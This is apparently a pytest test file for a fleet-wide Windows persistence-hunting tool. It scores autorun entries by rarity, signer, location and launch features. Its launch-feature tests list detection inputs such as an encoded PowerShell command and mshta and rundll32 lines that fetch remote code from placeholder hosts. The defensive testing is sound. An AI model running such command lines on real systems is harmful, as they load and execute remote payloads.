from __future__ import annotations

import math
from pathlib import Path

import pytest
import yaml

from rarestack.canon import Key
from rarestack.findings import KIND_HASH, KIND_STACK, Finding
from rarestack.models import Inventory
from rarestack.peer import group_sizes
from rarestack.score import (
    COMPONENT_ORDER,
    WeightsError,
    fleet_rarity,
    launch_features,
    load_weights,
    location_class,
    parse_weights,
    rank_rows,
    score_finding,
    signer_state,
)

W = load_weights()


def test_fleet_rarity_endpoints_and_monotonicity():
    assert fleet_rarity(1, 400) == 1.0
    assert fleet_rarity(400, 400) == 0.0
    assert fleet_rarity(3, 400) == pytest.approx(1 - math.log(3) / math.log(400))
    values = [fleet_rarity(n, 400) for n in (1, 2, 5, 50, 399, 400)]
    assert values == sorted(values, reverse=True)


@pytest.mark.parametrize(
    ("signer", "state"),
    [
        ("", "unsigned"),
        ("(Not verified) Contoso Ltd", "unsigned"),
        ("(Verified) Microsoft Corporation", "signed"),
        ("microsoft corporation", "signed"),
        ("Shady Software Inc", "unknown"),
    ],
)
def test_signer_state(signer, state):
    assert signer_state(signer, W) == state


@pytest.mark.parametrize(
    ("image", "launch", "features"),
    [
        ("powershell.exe", "powershell.exe -nop -encodedcommand abc", ("encoded_powershell",)),
        ("powershell.exe", "powershell.exe -ep bypass -file a.ps1", ()),
        ("mshta.exe", "mshta.exe http://x/a.hta", ("mshta", "script_host")),
        ("rundll32.exe", "rundll32.exe dfshim.dll,Open http://a/b", ("rundll32_url",)),
        ("rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL", ()),
        ("wscript.exe", "wscript.exe //b a.vbs", ("script_host",)),
        ("x.exe", "x.exe --silent", ()),
    ],
)
def test_launch_features(image, launch, features):
    assert launch_features(image, launch) == features


@pytest.mark.parametrize(
    ("category", "location", "expected"),
    [
        ("wmi", "wmi database entries", "wmi"),
        ("logon", r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", "run_key"),
        ("logon", r"HKLM\...\RunOnce", "run_key"),
        ("scheduled tasks", "task scheduler", "scheduled_task"),
        ("services", r"hklm\system\currentcontrolset\services", "service"),
        ("drivers", r"hklm\system\currentcontrolset\services", "driver"),
        ("winlogon", r"hklm\...\winlogon", "winlogon"),
        ("codecs", "somewhere", "other"),
    ],
)
def test_location_class(category, location, expected):
    assert location_class(category, location, W) == expected


def make_finding(kind=KIND_STACK, hosts=("a",), signer="", image="x.exe", launch="x.exe"):
    key = Key("logon", r"hkcu\...\run", image, launch)
    return Finding(kind, key, frozenset(hosts), "ab" if kind == KIND_HASH else "", 10, signer, ())


def test_components_are_weight_times_factor():
    inv = Inventory({f"h{i}": "d" for i in range(10)})
    sizes = group_sizes(inv.departments, inv)
    row = score_finding(make_finding(hosts=("h1",)), 10, sizes, inv, W)
    assert row.components["fleet_rarity"] == pytest.approx(W.fleet * 1.0)
    assert row.components["signer"] == W.unsigned
    assert row.components["location"] == W.location_classes["run_key"]
    assert row.components["hash"] == 0.0
    assert tuple(row.components) == COMPONENT_ORDER


def test_hash_disagreement_adds_its_weight():
    inv = Inventory({f"h{i}": "d" for i in range(10)})
    sizes = group_sizes(inv.departments, inv)
    row = score_finding(
        make_finding(KIND_HASH, ("h1", "h2"), "Microsoft Corporation"), 10, sizes, inv, W
    )
    assert row.components["hash"] == W.hash_disagreement
    assert row.components["signer"] == 0.0
    assert row.score == pytest.approx(sum(row.components.values()))


def test_ties_break_on_key_text():
    inv = Inventory({f"h{i}": "d" for i in range(10)})
    sizes = group_sizes(inv.departments, inv)
    rows = [
        score_finding(make_finding(image=name), 10, sizes, inv, W)
        for name in ("b.exe", "a.exe", "c.exe")
    ]
    ranked = rank_rows(rows)
    assert [r.key.image for r in ranked] == ["a.exe", "b.exe", "c.exe"]
    assert [r.key.image for r in rank_rows(reversed(rows))] == ["a.exe", "b.exe", "c.exe"]


def shipped() -> dict:
    return yaml.safe_load(
        (Path(__file__).parents[1] / "src" / "rarestack" / "weights.yaml").read_text(
            encoding="utf-8"
        )
    )


def test_custom_weights_change_the_score():
    data = shipped()
    data["signer"]["unsigned"] = 9.0
    heavy = parse_weights(data)
    inv = Inventory({f"h{i}": "d" for i in range(10)})
    sizes = group_sizes(inv.departments, inv)
    row = score_finding(make_finding(hosts=("h1",)), 10, sizes, inv, heavy)
    assert row.components["signer"] == 9.0


def test_weights_file_round_trip(tmp_path):
    path = tmp_path / "w.yaml"
    path.write_text(yaml.safe_dump(shipped()), encoding="utf-8")
    assert load_weights(path) == W


def test_missing_section_is_rejected():
    data = shipped()
    del data["hash_disagreement"]
    with pytest.raises(WeightsError, match="hash_disagreement"):
        parse_weights(data)


def test_unknown_location_class_is_rejected():
    data = shipped()
    data["location_risk"]["patterns"].append({"class": "nope", "match": "x"})
    with pytest.raises(WeightsError, match="nope"):
        parse_weights(data)


def test_non_mapping_weights_file_is_rejected(tmp_path):
    path = tmp_path / "w.yaml"
    path.write_text("- 1\n- 2\n", encoding="utf-8")
    with pytest.raises(WeightsError, match="mapping"):
        load_weights(path)
